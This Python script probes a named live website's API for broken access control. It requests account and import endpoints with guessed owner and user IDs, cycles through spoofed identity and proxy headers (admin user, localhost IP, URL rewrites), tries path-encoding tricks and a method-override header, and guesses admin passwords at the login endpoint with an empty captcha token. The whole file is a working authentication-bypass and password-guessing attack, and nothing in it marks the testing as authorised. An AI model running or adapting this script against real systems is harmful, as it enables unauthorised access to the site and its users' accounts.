import json, time, urllib.request, urllib.error, sys
BASE='https://g.hotkey.top'
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36'
def call(path, data=None, method=None, extra=None, to=10):
    h={'Origin':BASE,'Referer':BASE+'/','User-Agent':UA,'Accept':'application/json','Content-Type':'application/json'}
    if extra: h.update(extra)
    body=None
    if data is not None:
        body=json.dumps(data).encode(); method=method or 'POST'
    req=urllib.request.Request(BASE+path, data=body, headers=h, method=method or 'GET')
    try:
        r=urllib.request.urlopen(req, timeout=to)
        return r.status, r.headers.get('set-cookie',''), r.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e:
        return e.code, e.headers.get('set-cookie',''), e.read().decode('utf-8','replace')[:300]
    except Exception as e:
        return -1, '', 'ERR '+repr(e)[:120]
def show(tag,r):
    st,ck,b=r
    print('%s -> %s len=%d | %s'%(tag,st,len(b),b[:240].replace('\n',' ')), flush=True)
    if ck: print('   cookie:',ck[:200])
# baseline
show('GET /api/accounts', call('/api/accounts'))
show('GET /api/accounts?owner_id=1', call('/api/accounts?owner_id=1'))
show('GET /api/accounts?user_id=1', call('/api/accounts?user_id=1'))
show('GET /api/accounts/1?owner_id=1', call('/api/accounts/1?owner_id=1'))
show('GET /api/imports?owner_id=1', call('/api/imports?owner_id=1'))
show('GET /api/auth/google/url', call('/api/auth/google/url'))
show('GET /api/auth/google/url?owner_id=1', call('/api/auth/google/url?owner_id=1'))
show('GET /api/auth/google/url?account_id=1', call('/api/auth/google/url?account_id=1'))
show('GET /api/session', call('/api/session'))
show('GET /api/me', call('/api/me'))
# header bypass matrix
hdrs={'X-User-Id':'1','X-User':'1','X-Remote-User':'admin','X-Forwarded-User':'admin','X-Auth-User':'admin','X-Authenticated-User':'1','X-Forwarded-For':'127.0.0.1','X-Real-IP':'127.0.0.1','X-Original-URL':'/api/accounts','X-Rewrite-URL':'/api/accounts','X-Forwarded-Uri':'/api/accounts','X-Forwarded-Prefix':'/api/accounts','X-Api-Key':'vks_test','X-API-Token':'vks_test','X-Owner-Id':'1','X-Account-Id':'1','X-User-ID':'1'}
for k,v in hdrs.items():
    show('GET /api/accounts hdr %s=%s'%(k,v), call('/api/accounts', extra={k:v}))
# path tricks
for p in ['/api/accounts/1/','/api/accounts//1','/api/accounts/%31','/api/accounts/1%2f','/api/accounts/1;x','/api/accounts/1.json','/api/accounts/0','/api/accounts/-1','/api/accounts/*']:
    show('GET '+p, call(p))
# method / override
show('GET /api/accounts with X-HTTP-Method-Override GET', call('/api/accounts', extra={'X-HTTP-Method-Override':'GET'}))
# login attempts (spaced)
for pw in ['admin123','hotkey123','1keys123','Hotkey@2026']:
    r=call('/api/login', {'username':'admin','password':pw,'turnstile_token':''}, 'POST')
    show('POST /api/login admin/%s'%pw, r)
    time.sleep(4)
# wrong username to compare
show('POST /api/login root/wrong', call('/api/login', {'username':'root','password':'wrong','turnstile_token':''}, 'POST'))
print('DONE', time.strftime('%FT%TZ', time.gmtime()))
